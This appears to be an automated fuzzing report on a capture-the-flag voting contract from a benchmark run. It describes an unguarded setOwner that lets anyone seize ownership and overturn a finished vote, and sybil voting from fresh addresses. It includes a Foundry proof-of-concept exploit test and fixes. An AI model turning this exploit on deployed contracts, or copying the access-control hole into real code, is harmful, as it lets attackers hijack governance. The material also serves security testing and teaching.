# Ultrafuzz report

| Issue id | Title |
| --- | --- |
| M-01 | [[M-01] - `setOwner` has no access control, so anyone can seize ownership and reopen or extend the vote](#m-01---setowner-has-no-access-control-so-anyone-can-seize-ownership-and-reopen-or-extend-the-vote) |
| M-02 | [[M-02] - One vote per address lets any user cast unlimited votes from fresh addresses](#m-02---one-vote-per-address-lets-any-user-cast-unlimited-votes-from-fresh-addresses) |

The report contains 2 issues, with severity distribution 0 high, 2 medium, and 0 low.

Ultrafuzz is an automated smart-contract fuzzing campaign assistant. Issues below are machine-generated findings that must be manually validated. This report is not a security review and does not guarantee the protocol is secure.

## Run summary

- Run ID: `ctfbench-case-05-ultrafuzz`
- Repository: `unavailable`
- Commit: `unavailable`
- Elapsed time: `~0m 41s (share of a 7m 38s single-session run over 11 cases)`
- Models used: `Claude (Kiro workflow default model; the exact model version string is not exposed inside the session)`
- Tokens used: `unavailable`
- Estimated spend: `unavailable`
- Audit profile: `default (reduced, manually executed; see run.md)`

Target: `src/Contract.sol`, `CTFVoting`, a one-address-one-vote proposal vote with an owner.

## [M-01] - `setOwner` has no access control, so anyone can seize ownership and reopen or extend the vote

Attacker can call `setOwner(attacker)` which leads to the attacker passing every `onlyOwner` check. The attacker can then call `extendVoting` after `votingDeadline` has passed to reopen a finished vote, add their own proposals with `addProposal`, and keep extending the deadline until their proposal wins, overturning the original result.

### Severity

- **Impact**: Medium: No assets are held, but the voting outcome, the core function of the contract, can be overturned by any account.
- **Likelihood**: High: A single public call with no preconditions.
- **Source nodes**: `goal-roaming`, `dynamic:class:scsvs-auth`, `admin-config-boundaries`

### Proof of Concept

1. Voter votes for proposal 0 and the deadline passes; proposal 0 wins.
2. Attacker calls `setOwner(attacker)`, `extendVoting(10 days)` and `addProposal`.
3. Two attacker-controlled addresses vote for proposal 2, which becomes the winner.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "target/Contract.sol";

contract SetOwnerTest is Test {
    CTFVoting voting;
    address attacker = address(0xBAD);

    function setUp() public {
        string[] memory d = new string[](2);
        d[0] = "A";
        d[1] = "B";
        voting = new CTFVoting(1 days, d);
    }

    function test_anyoneTakesOwnershipAndReopensVoting() public {
        vm.prank(address(0x1));
        voting.vote(0);
        vm.warp(block.timestamp + 2 days); // voting ended, A wins
        assertEq(voting.winningProposal(), 0);

        vm.startPrank(attacker);
        voting.setOwner(attacker);
        voting.extendVoting(10 days); // reopen closed vote
        voting.addProposal("attacker proposal");
        vm.stopPrank();
        assertEq(voting.owner(), attacker);

        vm.prank(address(0x2)); voting.vote(2);
        vm.prank(address(0x3)); voting.vote(2);
        assertEq(voting.winningProposal(), 2, "result overturned after deadline");
    }
}
```

### Remediation

Add the `onlyOwner` modifier to `setOwner` and reject `address(0)`; also stop `extendVoting` from reopening a vote after `votingDeadline`.

## [M-02] - One vote per address lets any user cast unlimited votes from fresh addresses

Attacker can create any number of addresses and call `vote` from each, which leads to arbitrary vote counts for a chosen proposal, because `vote` checks only `hasVoted[msg.sender]` and has no voter registry, weight or eligibility check.

### Severity

- **Impact**: Medium: The vote result can be decided by whoever spends the most gas on new addresses.
- **Likelihood**: High: Any account can do it with ordinary transactions.
- **Source nodes**: `dynamic:threat:governance:sybil`, `goal-roaming`

### Proof of Concept

1. Attacker funds N fresh addresses with gas.
2. Each address calls `vote(target)`.
3. `winningProposal` returns the attacker's choice.

### Remediation

Gate `vote` on an eligibility source (allowlist, token snapshot or registered voters) instead of one vote per `msg.sender`.

## Property implementation coverage

`unavailable` (stateful invariant pipeline not run in this reduced mode).

## Goal search coverage

Threat goals and class goals were derived per case from the threat model; see the source nodes on each issue.

## Non-production outcomes

| Outcome | Classification | Reason |
| --- | --- | --- |
| `winningProposal` returns index 0 on ties or when no votes are cast | `spec-gated` | Tie and no-vote handling is not specified; the function silently picks the lowest index. |
